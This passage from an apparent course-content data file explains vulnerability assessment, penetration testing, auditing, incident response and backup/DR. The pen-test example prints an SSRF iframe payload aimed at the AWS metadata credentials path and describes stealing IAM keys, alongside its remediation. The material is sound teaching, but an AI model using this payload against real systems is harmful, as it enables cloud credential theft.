          "Vulnerability Assessment (VA) is the systematic, mostly automated scanning, identification, and CVSS risk-prioritization of known security weaknesses (missing patches, misconfigurations, weak TLS ciphers, exposed ports) across systems without actively exploiting them.",
        whyItExists:
          "Environments drift daily as new packages ship and CVEs are published; organizations need broad, repeatable visibility across thousands of hosts to patch critical flaws before attackers weaponize them.",
        howItWorks:
          "1. **Asset Discovery**: Enumerate live hosts, open ports, cloud buckets, and SBOM packages.\n2. **Credentialed vs Non-Credentialed Scans**: Authenticated scans log into hosts to inspect exact OS patch levels and local config (far fewer false positives than unauthenticated external scans).\n3. **CVSS Scoring & Prioritization**: Rank findings by **CVSS** (0.0–10.0) + **EPSS / CISA KEV** (actively exploited in the wild) + asset criticality.\n4. **Remediation Tracking**: Patch, harden config, or document compensating controls.",
        keyDetails: [
          "VA asks **'What weaknesses exist and how severe are they?'** (breadth, non-intrusive); Pen Testing asks **'Can an attacker actually exploit and chain them?'** (depth).",
          "**Authenticated (Credentialed) scans** are vastly more accurate than unauthenticated port scans.",
          "**False Positive** = scanner flags a patched/backported package as vulnerable; **False Negative** = scanner misses a real flaw (e.g., business logic bug)."
        ],
        workedExample: {
          title: "Prioritizing 400 Scan Findings Using CVSS + Exposure",
          scenario:
            "Nessus/Trivy flags 400 issues: `CVE-A` (CVSS 9.8 RCE on Internet-facing NGINX) and `CVE-B` (CVSS 9.1 local privilege escalation on an air-gapped lab server).",
          expectedOutcome:
            "VA triage prioritizes `CVE-A` as P0 immediate patch because high CVSS + Internet exposure + active exploitability creates maximum immediate risk."
        },
        visual: {
          title: "Continuous Vulnerability Management Loop",
          caption: "Breadth-first discovery and risk-based prioritization across all infrastructure.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "disc", title: "1. Discover Assets", items: ["Hosts, Containers, APIs", "SBOM dependencies"], tone: "neutral" },
              { id: "scan", title: "2. Automated Scan", items: ["Credentialed Nessus/Trivy", "SAST / DAST checks"], tone: "accent" },
              { id: "prio", title: "3. Risk Triage", items: ["CVSS + KEV + Exposure", "Filter false positives"], tone: "warn" },
              { id: "fix", title: "4. Patch & Verify", items: ["Apply updates / SLA", "Re-scan to close"], tone: "success" }
            ],
            links: [
              { from: "disc", to: "scan", label: "Scope" },
              { from: "scan", to: "prio", label: "Findings" },
              { from: "prio", to: "fix", label: "SLA Tickets" }
            ]
          },
          components: [
            { label: "Automated Scan", desc: "Broad, non-destructive detection of known CVEs and misconfigurations." },
            { label: "Risk Triage", desc: "Combines CVSS base score with real-world exposure and exploit availability." },
            { label: "Patch & Verify", desc: "Confirms remediation by re-scanning rather than assuming a ticket fixed it." }
          ],
          walkthroughSteps: [
            "Inventory all servers, containers, and cloud endpoints so shadow IT isn't missed.",
            "Run credentialed vulnerability scanners (OS patches + SAST/SCA) without exploiting targets.",
            "Rank findings by CVSS + Internet exposure + active exploitation, patch within SLA, and re-scan to verify."
          ]
        },
        examples: [
          {
            title: "Container Image CVE Scan with Trivy",
            description: "Automated vulnerability assessment inside CI/CD pipelines failing builds on Critical CVEs.",
            language: "bash",
            code: "trivy image --severity HIGH,CRITICAL --exit-code 1 myapp:latest",
            output: "Detected 2 CRITICAL CVEs in openssl 3.0.1 -> Exit code 1 blocks unsafe deploy"
          }
        ],
        complexity: {
          notes: "Automated scanners evaluate thousands of hosts in minutes vs weeks for manual penetration tests."
        },
        prosCons: {
          advantages: [
            "Fast, repeatable, low-risk, and covers 100% of an organization's IP/package surface"
          ],
          disadvantages: [
            "Cannot detect multi-step business logic flaws or chained exploits",
            "Generates false positives (e.g., Debian/RHEL backported security patches keeping old version numbers)"
          ],
          useCases: [
            "Weekly infrastructure CVE scanning, CI/CD dependency gates, cloud CSPM"
          ]
        },
        examPoints: [
          "**Vulnerability Assessment** = automated broad identification & ranking (passive/safe, does NOT exploit); **Penetration Testing** = active simulated exploitation.",
          "**Credentialed scans** see installed packages/configs directly, cutting false positives vs unauthenticated scans.",
          "**CVSS** measures technical severity (0–10); real prioritization also factors in asset exposure and CISA KEV active exploitation."
        ],
        relatedConceptIds: ["sec-penetration-testing", "sec-security-auditing", "sec-standards-frameworks"],
        quickRevision: [
          {
            id: "qr-va-1",
            type: "Comparison",
            question: "Why should organizations run Credentialed (Authenticated) vulnerability scans instead of only external unauthenticated scans?",
            answer: "Credentialed scans inspect exact local packages, patches, and registry/config files directly, dramatically reducing false positives and missed local flaws.",
            explanation: "Unauthenticated scans only guess versions from exposed network banners."
          },
          {
            id: "qr-va-2",
            type: "Conceptual",
            question: "Does a Vulnerability Assessment actively exploit discovered flaws to steal sample data?",
            answer: "No—VA stops at safe identification and prioritization; active exploitation belongs to Penetration Testing.",
            explanation: "This keeps VA safe to run frequently in production without risking service crashes."
          }
        ]
      },
      {
        id: "sec-penetration-testing",
        title: "Penetration Testing (Ethical Hacking)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Security Testing & Auditing",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Penetration Testing (Pen Testing) is an authorized, time-boxed simulated cyberattack in which ethical hackers actively attempt to exploit vulnerabilities, chain misconfigurations, and pivot through systems to measure real-world business impact.",
        whyItExists:
          "Automated scanners miss chained flaws (e.g., combining an SSRF bug + an internal unauthenticated Redis instance + SSH key write) and business-logic bypasses (like applying a negative discount quantity).",
        howItWorks:
          "1. **Rules of Engagement (RoE)**: Written authorization, exact IP/domain scope, blackout windows, and emergency contacts (mandatory legal boundary!).\n2. **Phases**: Reconnaissance (OSINT) -> Scanning & Enumeration -> **Exploitation** -> Post-Exploitation / Lateral Pivot -> Cleanup & Executive/Technical Reporting.\n3. **Knowledge Models**:\n   - **Black-Box**: Zero prior knowledge (simulates external attacker).\n   - **White-Box**: Full source code, architecture diagrams, credentials (maximum depth per hour).\n   - **Gray-Box**: Partial info, e.g., standard user login (most cost-effective for web apps).",
        keyDetails: [
          "**Written Rules of Engagement (RoE) / Authorization** is legally mandatory before touching any target.",
          "Chaining vulnerabilities proves true risk that individual CVSS scores overlook.",
          "**Red Team** = full-scope covert adversary emulation (testing detection & SOC response too); **Blue Team** = defenders; **Purple Team** = collaborative Red + Blue tuning."
        ],
        workedExample: {
          title: "Gray-Box Pen Test Chaining SSRF to Cloud Metadata Takeover",
          scenario:
            "Tester receives a standard user login (Gray-Box) on an invoice PDF generator.",
          expectedOutcome:
            "Scanner saw no SQLi. Tester discovers the PDF HTML renderer fetches `<iframe src=\"http://169.254.169.254/latest/meta-data/iam/security-credentials/\">` (SSRF), extracting AWS IAM role keys and proving full S3 bucket read impact in the final report."
        },
        visual: {
          title: "Penetration Testing Methodology & Knowledge Scopes",
          caption: "Authorized active exploitation chains flaws to prove real impact and remediations.",
          spec: {
            kind: "state-steps",
            steps: [
              {
                stepTitle: "1. Pre-Engagement & Rules of Engagement (RoE)",
                statusNote: "Signed scope & legal permission mandatory",
                cells: [
                  { label: "Black-Box (Zero Info)", highlight: "dim" },
                  { label: "Gray-Box (User Creds)", highlight: "accent" },
                  { label: "White-Box (Source+Arch)", highlight: "success" }
                ]
              },
              {
                stepTitle: "2. Recon -> Enum -> Active Exploitation & Pivot",
                statusNote: "Chains low/medium flaws into real impact",
                cells: [
                  { label: "OSINT & Port Enum", highlight: "accent" },
                  { label: "Exploit SSRF / BOLA", highlight: "warn" },
                  { label: "Prove Access (No Destruction)", highlight: "error" }
                ]
              },
              {
                stepTitle: "3. Cleanup, Report & Retest",
                statusNote: "Remove test artifacts + actionable fixes",
                cells: [
                  { label: "Exec Summary + PoC", highlight: "success" },
                  { label: "Retest Patch", highlight: "success" }
                ]
              }
            ]
          },
          components: [
            { label: "Rules of Engagement", desc: "Defines allowed targets, methods (e.g., no DoS), and legal authorization." },
            { label: "Exploit Chaining", desc: "Connects multiple minor bugs (SSRF + IMDSv1) into critical impact." },
            { label: "Black / Gray / White Box", desc: "Trades realism (Black) against deep code-level coverage (White)." }
          ],
          walkthroughSteps: [
            "Obtain signed Rules of Engagement defining exact scope and Black/Gray/White-Box knowledge tier.",
            "Enumerate endpoints, actively exploit flaws, and test lateral pivoting without causing destructive outages.",
            "Clean up test shells/accounts, deliver reproducible PoC reports, and retest after engineering patches."
          ]
        },
        examples: [
          {
            title: "Safe SSRF Defense: Enforcing IMDSv2 Session Tokens",
            description: "Remediation for the SSRF-to-cloud-metadata chain uncovered in the worked example.",
            language: "bash",
            code: "aws ec2 modify-instance-metadata-options --instance-id i-0abc123 \\\n  --http-tokens required --http-endpoint enabled",
            output: "Unauthenticated GET http://169.254.169.254/... via SSRF now returns 401 Unauthorized"
          }
        ],
        comparisonTable: {
          title: "Vulnerability Assessment vs Penetration Testing",
          headers: ["Dimension", "Vulnerability Assessment", "Penetration Testing"],
          rows: [
            ["Goal", "Find & rank known weaknesses broadly", "Exploit & chain flaws to prove real impact"],
            ["Execution", "Mostly automated scanners", "Human-led creative exploitation"],
            ["Exploits Targets?", "No (non-intrusive)", "Yes (within signed RoE)"],
            ["Frequency", "Weekly / Continuous in CI", "Annually / Major releases"]
          ]
        },
        complexity: {
          notes: "Manual expert effort (1–3 weeks); expensive but catches complex logic and chained flaws automated tools miss."
        },
        prosCons: {
          advantages: [
            "Uncovers chained exploits, business logic bugs, and BOLA/IDOR flaws",
            "Satisfies compliance mandates (PCI-DSS, SOC 2) and tests SOC alertness"
          ],
          disadvantages: [
            "Point-in-time snapshot—new code shipped next week can reintroduce bugs",
            "Active exploitation risks unintended instability if RoE/backups aren't disciplined"
          ],
          useCases: [
            "Pre-launch SaaS / fintech app testing, Red/Purple team exercises"
          ]
        },
        examPoints: [
          "Black-Box = zero insider info; White-Box = full source/diagrams; Gray-Box = partial credentials (most common for web apps).",
          "NEVER scan or exploit any system without explicit written **Rules of Engagement (RoE)** authorization.",
          "**Red Team** = offensive adversary simulation; **Blue Team** = defenders/SOC; **Purple Team** = joint collaboration."
        ],
        relatedConceptIds: ["sec-vulnerability-assessment", "sec-security-auditing", "sec-incident-response"],
        quickRevision: [
          {
            id: "qr-pentest-1",
            type: "Comparison",
            question: "Compare Black-Box, Gray-Box, and White-Box penetration testing.",
            answer: "Black-Box gives zero internal info; White-Box gives full source code/architecture; Gray-Box gives partial info (such as a standard user account).",
            explanation: "Gray-Box balances realism with efficiency by skipping redundant reconnaissance to focus on privilege escalation and logic bugs."
          },
          {
            id: "qr-pentest-2",
            type: "Conceptual",
            question: "What is the role of a Purple Team?",
            answer: "Facilitating direct collaboration between Red Team attackers and Blue Team defenders to rapidly close detection gaps.",
            explanation: "Instead of operating in secret silos, Red executes a technique and Blue immediately verifies SIEM/EDR alerts."
          }
        ]
      },
      {
        id: "sec-security-auditing",
        title: "Security Auditing & Compliance Verification",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Security Testing & Auditing",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Security auditing is a structured, independent, evidence-based evaluation measuring whether an organization's technical controls, logs, access policies, and operational processes actually conform to internal policies and external standards (such as SOC 2, ISO 27001, or PCI-DSS).",
        whyItExists:
          "Having a written password policy or RBAC document means nothing if orphaned ex-employee accounts remain active, S3 buckets are public, or audit logs aren't retained for 365 days.",
        howItWorks:
          "1. **Scope & Criteria**: Select baseline standard (e.g., CIS Benchmark, ISO 27001 Annex A).\n2. **Evidence Collection**: Sample IAM user lists, HR termination dates, firewall configs, backup restore logs, and encryption settings.\n3. **Control Testing**: Compare actual system state against policy (e.g., verify 100% of terminated employees lost SSO access within 24h).\n4. **Audit Report & CAP**: Document Compliant Controls, Observations, and Non-Conformities with a Corrective Action Plan (CAP).",
        keyDetails: [
          "Auditing checks **compliance & control effectiveness** against a baseline; VA/Pen Testing hunt **technical vulnerabilities/exploits**.",
          "Independence matters: Auditors must not audit their own work (Separation of Duties).",
          "Continuous compliance automation (CSPM / AWS Config) monitors drift daily instead of scrambling once a year."
        ],
        workedExample: {
          title: "Access-Revocation Audit Catching Orphaned Accounts",
          scenario:
            "External SOC 2 auditor pulls Q1 HR termination records (12 departed employees) and cross-checks them against active GitHub, AWS IAM, and VPN accounts.",
          expectedOutcome:
            "Auditor discovers `bob.contractor` left on Feb 10 yet retained an active AWS IAM access key until Mar 28. Recorded as an **Access Control Non-Conformity**, driving automated SCIM offboarding from HRIS -> IdP."
        },
        visual: {
          title: "Evidence-Based Security Audit Workflow",
          caption: "Auditors verify real technical artifacts against policy baselines independently.",
          spec: {
            kind: "table-transform",
            beforeTitle: "Written Security Policy Baseline",
            beforeHeaders: ["Control ID", "Policy Requirement", "Target SLA"],
            beforeRows: [
              ["AC-01", "Revoke SSO/IAM on termination", "< 24 hours"],
              ["ENC-02", "Encrypt all prod DBs at rest", "100% AES-256"],
              ["LOG-03", "Retain immutable auth logs", ">= 365 days"]
            ],
            afterTitle: "Independent Audit Verification Results",
            afterTables: [
              {
                name: "Sampled Evidence & Findings",
                headers: ["Control ID", "Observed Evidence", "Audit Verdict"],
                rows: [
                  ["AC-01", "11/12 revoked <2h; bob.contractor active 46 days", "NON-CONFORMITY (Fix via SCIM)"],
                  ["ENC-02", "All 14 RDS instances KMS AES-256 enabled", "PASS (Compliant)"],
                  ["LOG-03", "WORM S3 log bucket retention = 400 days", "PASS (Compliant)"]
                ]
              }
            ]
          },
          components: [
            { label: "Policy Baseline", desc: "Measurable SLA or standard requirement (e.g., revoke access <24h)." },
            { label: "Objective Evidence", desc: "Actual IAM logs, AWS configs, and HR timestamps rather than verbal assurances." },
            { label: "Non-Conformity & CAP", desc: "Triggers automated remediation (SCIM sync) and follow-up re-testing." }
          ],
          walkthroughSteps: [
            "Map each internal policy or compliance control (`AC-01`, `ENC-02`, `LOG-03`) to testable evidence.",
            "Pull raw system configurations and HR termination logs independently to test compliance.",
            "Flag discrepancies (`bob.contractor` orphaned key) as Non-Conformities requiring systemic remediation."
          ]
        },
        examples: [
          {
            title: "Auditing Orphaned IAM Keys via AWS CLI",
            description: "Quick scriptable evidence check for unused/stale IAM credentials.",
            language: "bash",
            code: "aws iam generate-credential-report\naws iam get-credential-report --query 'Content' --output text | base64 -d | cut -d, -f1,4,10",
            output: "user,password_enabled,access_key_1_last_used_date\nbob.contractor,false,2026-02-09T14:12:00+00:00  # Flag for revocation!"
          }
        ],
        complexity: {
          notes: "Manual annual audits are sample-based; automated CSPM checks evaluate 100% of cloud resources continuously."
        },
        prosCons: {
          advantages: [
            "Exposes operational drift (orphaned keys, unencrypted snapshots) before breaches occur",
            "Builds customer and regulator trust via independent attestation"
          ],
          disadvantages: [
            "'Checkbox compliance' alone does not guarantee security against zero-days or social engineering"
          ],
          useCases: [
            "SOC 2 Type II, ISO 27001 surveillance audits, PCI-DSS ROC"
          ]
        },
        examPoints: [
          "Compliance ≠ Security: Passing an audit confirms baseline adherence, NOT immunity from attacks.",
          "Auditors require **independence** (do not audit controls you operate yourself).",
          "SOC 2 Type I tests control *design* at a point in time; SOC 2 Type II tests *operating effectiveness* over months (e.g., 6–12 months)."
        ],
        relatedConceptIds: ["sec-accounting-auditing", "sec-standards-frameworks", "sec-vulnerability-assessment"],
        quickRevision: [
          {
            id: "qr-aud-1",
            type: "Comparison",
            question: "What is the difference between a Security Audit and a Penetration Test?",
            answer: "A Security Audit checks whether configurations, logs, and policies comply with a formal standard; a Penetration Test actively tries to exploit weaknesses to breach systems.",
            explanation: "Both are complementary: auditing catches stale accounts and missing log retention, while pen testing catches exploitable logic chains."
          },
          {
            id: "qr-aud-2",
            type: "Technical",
            question: "How does SOC 2 Type II differ from SOC 2 Type I?",
            answer: "Type I evaluates whether security controls are properly designed at one point in time; Type II proves those controls operated effectively over an audit window (e.g., 6–12 months).",
            explanation: "Enterprise buyers strongly prefer SOC 2 Type II because it verifies sustained operational discipline."
          }
        ]
      },
      {
        id: "sec-incident-response",
        title: "Incident Response Lifecycle (NIST SP 800-61)",
        difficulty: "Intermediate",
        estimatedReadMins: 6,
        subtopic: "Resilience & Operations",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Incident Response (IR) is the structured, repeatable organizational workflow for preparing for, detecting, containing, eradicating, recovering from, and learning from cybersecurity incidents to minimize damage and downtime.",
        whyItExists:
          "Ad-hoc panic during a live breach causes fatal mistakes—like rebooting a compromised host (wiping volatile RAM forensics) or tipping off an attacker before isolating their persistence.",
        howItWorks:
          "Under **NIST SP 800-61**, IR has 4 core phases (commonly expanded into 6 steps):\n1. **Preparation**: Playbooks, CSIRT roles, SIEM telemetry, offline backups, EDR agents, tabletop drills.\n2. **Detection & Analysis**: Triage SIEM alerts, validate true incident vs false positive, preserve volatile RAM/logs (**Chain of Custody**).\n3. **Containment, Eradication & Recovery**:\n   - *Containment*: Stop the bleeding (network-isolate host via EDR, revoke compromised tokens—**avoid wiping before forensics**).\n   - *Eradication*: Remove malware, close root cause vulnerability, rotate all secrets.\n   - *Recovery*: Restore clean systems from verified backups and monitor closely.\n4. **Post-Incident Activity (Lessons Learned)**: Blameless post-mortem updating detections and playbooks.",
        keyDetails: [
          "Order of Volatility (RFC 3227): Capture **CPU registers/RAM -> Network connections -> Running processes -> Disk -> Logs** (most volatile first!).",
          "**Containment comes BEFORE Eradication**—don't delete an infected VM mid-incident without isolating & snapshotting evidence first.",
          "Chain of Custody documents every person, timestamp, and SHA-256 hash of forensic images so evidence holds up legally."
        ],
        workedExample: {
          title: "Handling a Compromised Production API Server via NIST IR",
          scenario:
            "EDR alerts at 04:10 UTC that `prod-api-03` spawned an unknown crypto-miner / reverse shell to `198.51.100.77`.",
          expectedOutcome:
            "(1) **Detect**: Confirm anomalous C2 socket. (2) **Contain**: Isolate `prod-api-03` network via EDR (don't power off—snapshot RAM + disk!). (3) **Eradicate**: Revoke IAM/DB secrets, patch exposed dependency, terminate rogue instance. (4) **Recover**: Deploy clean immutable AMI. (5) **Lessons Learned**: Add CI Trivy gate."
        },
        visual: {
          title: "NIST SP 800-61 Incident Response Lifecycle",
          caption: "Structured progression from Preparation through Containment, Eradication, Recovery, and Lessons Learned.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
              { id: "prep", title: "1. Preparation", items: ["Playbooks & Drills", "SIEM / EDR / Backups"], tone: "neutral" },
              { id: "det", title: "2. Detection & Analysis", items: ["Triage IOCs", "Preserve RAM & Logs"], tone: "accent" },
              { id: "cont", title: "3. Contain → Eradicate → Recover", items: ["Isolate host (no wipe)", "Patch + Rotate Keys", "Restore clean AMI"], tone: "warn" },
              { id: "post", title: "4. Post-Incident", items: ["Blameless RCA", "Tune SIEM rules"], tone: "success" }
            ],
            links: [
              { from: "prep", to: "det", label: "Alert" },
              { from: "det", to: "cont", label: "Confirmed" },
              { from: "cont", to: "post", label: "Closed" },
              { from: "post", to: "prep", label: "Feedback Loop" }
            ]
          },
          components: [
            { label: "Preparation", desc: "Proactive readiness before an attack happens (tools, contacts, legal counsel)." },
            { label: "Detection & Analysis", desc: "Distinguishes false positives from real incidents and captures volatile evidence." },
            { label: "Contain / Eradicate / Recover", desc: "Isolates spread, eliminates attacker footholds/root cause, and restores trusted operations." }
          ],
          walkthroughSteps: [
            "Preparation equips teams with playbooks, immutable backups, and SIEM/EDR visibility ahead of time.",
            "Detection & Analysis validates alerts and captures volatile evidence (RAM, sockets) following Order of Volatility.",
            "Containment isolates affected hosts immediately; Eradication removes persistence and patches the bug; Recovery restores clean builds; Post-Incident feeds lessons back into Preparation."
          ]
        },
        examples: [
          {
            title: "Forensic Evidence Hashing for Chain of Custody",
            description: "Recording cryptographic SHA-256 digests immediately upon acquiring memory/disk images.",
            language: "bash",
            code: "sha256sum prod-api-03-mem.raw prod-api-03-disk.img > evidence_hashes.txt\ncat evidence_hashes.txt",
            output: "8b1a9953c4611296a827abf8c47804d7...  prod-api-03-mem.raw  (sealed in WORM vault)"
          }
        ],
        complexity: {
          notes: "Mean Time to Detect (MTTD) and Mean Time to Contain (MTTC) drive breach cost exponentially."
        },
        prosCons: {
          advantages: [
            "Eliminates chaotic improvisation under pressure and preserves forensic/legal evidence",
            "Blameless post-mortems turn incidents into permanent engineering hardening"
          ],
          disadvantages: [
            "Playbooks rot rapidly unless practiced via quarterly tabletop exercises"
          ],
          useCases: [
            "Ransomware outbreaks, leaked cloud IAM keys, web breach CSIRT response"
          ]
        },
        examPoints: [
          "NIST SP 800-61 4-phase cycle: **Preparation -> Detection & Analysis -> Containment, Eradication & Recovery -> Post-Incident Activity**.",
          "First active response to a confirmed compromise is **Containment** (network isolation)—NEVER immediately format or power down without preserving volatile RAM if forensics are needed.",
          "Order of Volatility: Registers/Cache -> RAM -> Network state -> Running processes -> Disk -> Offsite backups."
        ],
        relatedConceptIds: ["sec-ransomware", "sec-backup-dr", "sec-accounting-auditing"],
        quickRevision: [
          {
            id: "qr-ir-1",
            type: "Scenario",
            question: "An analyst finds active ransomware running on a critical server. Should they pull the power plug or network-isolate the server first?",
            answer: "Network-isolate the server first (unplug Ethernet / EDR isolate) while capturing RAM if feasible.",
            explanation: "Isolating stops lateral spread immediately without destroying volatile encryption keys or attacker memory artifacts."
          },
          {
            id: "qr-ir-2",
            type: "Technical",
            question: "What are the 4 overarching phases of the NIST SP 800-61 Incident Response Lifecycle?",
            answer: "1. Preparation, 2. Detection & Analysis, 3. Containment, Eradication & Recovery, 4. Post-Incident Activity.",
            explanation: "Lessons learned in Phase 4 loop directly back to improve Preparation."
          }
        ]
      },
      {
        id: "sec-backup-dr",
        title: "Backup & Disaster Recovery (RPO, RTO & 3-2-1)",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Resilience & Operations",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Backup & Disaster Recovery (DR) ensures business continuity and Availability after ransomware, hardware failure, or site outages by enforcing recovery objectives—**RPO** (max tolerable data loss) and **RTO** (max tolerable downtime)—using resilient multi-copy backup topologies.",
        whyItExists:
          "RAID mirrors and live replication protect against single-disk hardware failures, NOT accidental `DROP TABLE` commands or ransomware encryption—because deletions replicate instantly across mirrors!",
        howItWorks:
          "1. **RPO (Recovery Point Objective)**: Maximum acceptable data loss measured backward in time (e.g., RPO = 15 mins means backups/WAL logs must capture state at least every 15 mins).\n2. **RTO (Recovery Time Objective)**: Maximum acceptable downtime after an outage until service is restored (e.g., RTO = 1 hour).\n3. **3-2-1-1-0 Backup Rule**: Keep **3** copies of data, on **2** different media types, **1** copy offsite, **1** copy **air-gapped / WORM-immutable**, with **0** errors verified by regular restore tests.\n4. **Backup Types**: Full (complete copy, slowest backup / fastest restore), Incremental (changes since *last* backup, fastest backup / longest restore chain), Differential (changes since *last Full*, balances restore to Full + latest Diff).",
        keyDetails: [
          "**RPO** = 'How much data can we afford to lose?' (backup frequency); **RTO** = 'How fast must we be back online?' (recovery speed).",
          "**RAID is NOT a backup**: RAID protects availability against disk death, not malware, corruption, or deletion.",
          "DR Site Tiers: **Hot Site** (live synced, near-zero RTO, costly) > **Warm Site** (hardware ready, hours RTO) > **Cold Site** (empty rack/power, days RTO)."
        ],
        workedExample: {
          title: "Designing PostgreSQL DR for RPO = 5 mins, RTO = 30 mins",
          scenario:
            "A fintech ledger loses its primary region at 14:00 due to ransomware/outage. Last nightly Full backup ran at 02:00; WAL segments ship to an immutable WORM bucket every 5 minutes.",
          expectedOutcome:
            "Restoring the 02:00 Full backup + replaying WAL segments up to 13:55 recovers transactions with **<=5 minutes data loss (RPO)** within **25 minutes (RTO < 30 mins)**."
        },
        visual: {
          title: "RPO (Data Loss Window) vs RTO (Downtime Window) on Incident Timeline",
          caption: "Backup frequency bounds RPO backward; recovery automation bounds RTO forward.",
          spec: {
            kind: "gantt-timeline",
            axisLabel: "Disaster Timeline: Last Backup ---> Incident ---> Restored Service",
            rows: [
              {
                lane: "RPO (Data Loss)",
                segments: [
                  { label: "Last Backup 13:55", startPct: 10, widthPct: 15, tone: "success" },
                  { label: "RPO <= 5m Loss", startPct: 25, widthPct: 20, tone: "warn" },
                  { label: "Incident @ 14:00", startPct: 45, widthPct: 5, tone: "error" }
                ]
              },
              {
                lane: "RTO (Downtime)",
                segments: [
                  { label: "Incident @ 14:00", startPct: 45, widthPct: 5, tone: "error" },
                  { label: "Restore + Replay WAL (RTO <= 30m)", startPct: 50, widthPct: 32, tone: "accent" },
                  { label: "Online 14:25", startPct: 82, widthPct: 15, tone: "success" }
                ]
              }
            ]
          },
          components: [
            { label: "RPO Window", desc: "Time between the last verified immutable backup/WAL and the disaster; measures max data loss." },
            { label: "Incident Point", desc: "Moment service drops offline or ransomware triggers." },
            { label: "RTO Window", desc: "Duration from disaster onset until systems pass health checks and resume serving users." }
          ],
          walkthroughSteps: [
            "At 13:55, the latest WAL log/incremental snapshot lands safely in immutable offsite storage.",
            "When disaster strikes at 14:00, only the 5-minute window (13:55–14:00) is at risk (RPO = 5 mins).",
            "Operations spins up clean infrastructure and replays the backup + WAL logs, resuming service at 14:25 (RTO = 25 mins)."
          ]
        },
        examples: [
          {
            title: "Comparison of Full, Differential & Incremental Restore Chains",
            description: "Monday–Wednesday backup sequence after Sunday Full backup.",
            language: "text",
            code: "Sun: Full (100 GB)\nMon: +10 GB | Tue: +12 GB | Wed (Crash): +8 GB\n-> Incremental Restore needs: Sun Full + Mon + Tue + Wed (4 restores)\n-> Differential Restore needs: Sun Full + Wed Diff only (2 restores)",
            output: "Differential trades slightly larger daily backups for faster 2-step RTO"
          }
        ],
        comparisonTable: {
          title: "Full vs Incremental vs Differential Backups",
          headers: ["Type", "What It Copies", "Backup Speed & Space", "Restore Speed (RTO)"],
          rows: [
            ["Full", "100% of selected data", "Slowest / Largest", "Fastest (1 archive)"],
            ["Incremental", "Changes since LAST backup (any type)", "Fastest / Smallest", "Slowest (Full + every Incremental)"],
            ["Differential", "Changes since LAST FULL backup", "Moderate / Grows daily", "Fast (Full + latest Differential)"]
          ]
        },
        complexity: {
          notes: "Cold -> Warm -> Hot DR tiers decrease RTO exponentially while increasing idle infrastructure cost."
        },
        prosCons: {
          advantages: [
            "3-2-1-1-0 immutable backups provide the ultimate survival net against ransomware and cloud account hijacks"
          ],
          disadvantages: [
            "Untested backups fail silently when needed most ('Schrödinger's backup')"
          ],
          useCases: [
            "Database point-in-time recovery (PITR), multi-region disaster recovery drills"
          ]
        },
        examPoints: [
          "**RPO** = Maximum tolerable data loss (time backward); **RTO** = Maximum tolerable downtime (time forward).",
          "**3-2-1 Rule**: 3 copies, 2 different media, 1 offsite (+1 immutable/offline, 0 restore errors).",
          "**Incremental** requires Full + ALL subsequent incrementals to restore; **Differential** requires only Full + latest Differential."
        ],
        relatedConceptIds: ["sec-ransomware", "sec-incident-response", "sec-cia-triad"],
        quickRevision: [
          {
            id: "qr-sec-dr-1",
            type: "Comparison",
            question: "Distinguish RPO from RTO with a concrete example.",
            answer: "RPO is max tolerable data loss (e.g., hourly backups -> up to 1 hr data lost); RTO is max tolerable downtime (e.g., system back up within 2 hrs).",
            explanation: "RPO dictates how often you back up; RTO dictates how fast your restore infrastructure/failover must run."
          },
          {
            id: "qr-sec-dr-2",
            type: "Scenario",
            question: "A company runs Full backups on Sunday and Incremental backups Mon–Thu. Friday morning the server dies. Which backups must be restored?",
            answer: "Sunday's Full backup PLUS Monday, Tuesday, Wednesday, and Thursday Incremental backups in order.",
            explanation: "If Tuesday's incremental tape is corrupted, Wednesday and Thursday incrementals cannot restore completely."
          }
        ]
      },
      {
        id: "sec-standards-frameworks",
        title: "Security Standards, Frameworks & Regulations",
        difficulty: "Beginner",
        estimatedReadMins: 5,
        subtopic: "Resilience & Operations",
        syllabusTags: ["Information & Cyber Security (10%)"],
        definition:
          "Security standards, frameworks, and regulations provide structured control baselines and legal mandates—such as ISO/IEC 27001, NIST CSF, OWASP Top 10, PCI-DSS, and GDPR—that guide organizations in building, certifying, and governing information security programs.",
        whyItExists:
          "Without common frameworks, every company would reinvent security controls inconsistently, suppliers could not verify partner security (SOC 2 / ISO 27001), and regulators could not enforce citizen privacy or payment safety.",
        howItWorks:
          "1. **ISO/IEC 27001**: International certifiable standard for establishing an **ISMS** (Information Security Management System) using Plan-Do-Check-Act and Annex A controls.\n2. **NIST Cybersecurity Framework (CSF 2.0)**: Voluntary risk-management lifecycle across 6 functions: **Govern, Identify, Protect, Detect, Respond, Recover**.\n3. **PCI-DSS**: Mandatory technical/operational standard for any entity storing, processing, or transmitting payment cardholder data.\n4. **GDPR (EU) / HIPAA (US Health)**: Legal privacy regulations mandating breach notification (72h in GDPR), data minimization, consent, and ePHI safeguards.\n5. **OWASP Top 10**: Industry-standard consensus ranking the most critical web application risks (Broken Access Control, Cryptographic Failures, Injection).",
        keyDetails: [
          "**ISO 27001** certifies an organization's ISMS globally; **SOC 2** provides CPA-attested Trust Services Criteria reports widely used in SaaS.",
          "**NIST CSF 2.0** adds **Govern** alongside Identify, Protect, Detect, Respond, Recover.",
          "**GDPR** enforces strict privacy rights ('right to be forgotten', 72-hour breach reporting, fines up to 4% global turnover); **PCI-DSS** applies to credit card data."
        ],
        workedExample: {
          title: "Mapping a SaaS Breach Response to Regulatory & Framework Rules",
          scenario:
            "A European SaaS app storing customer names and Stripe tokens experiences unauthorized database read access.",
          expectedOutcome:
            "**NIST CSF** guides Detect -> Respond -> Recover; **GDPR** triggers mandatory 72-hour notification to the supervisory authority; **PCI-DSS** scope is minimized because raw PANs were tokenized via Stripe rather than stored locally; **OWASP Top 10** guides fixing the Broken Access Control (A01) root cause."
        },
        visual: {
          title: "NIST CSF 2.0 Core Functions & Compliance Landscape",
          caption: "Governance oversees technical engineering, operations, and legal compliance together.",
          spec: {
            kind: "architecture-flow",
            layout: "horizontal",
            boxes: [
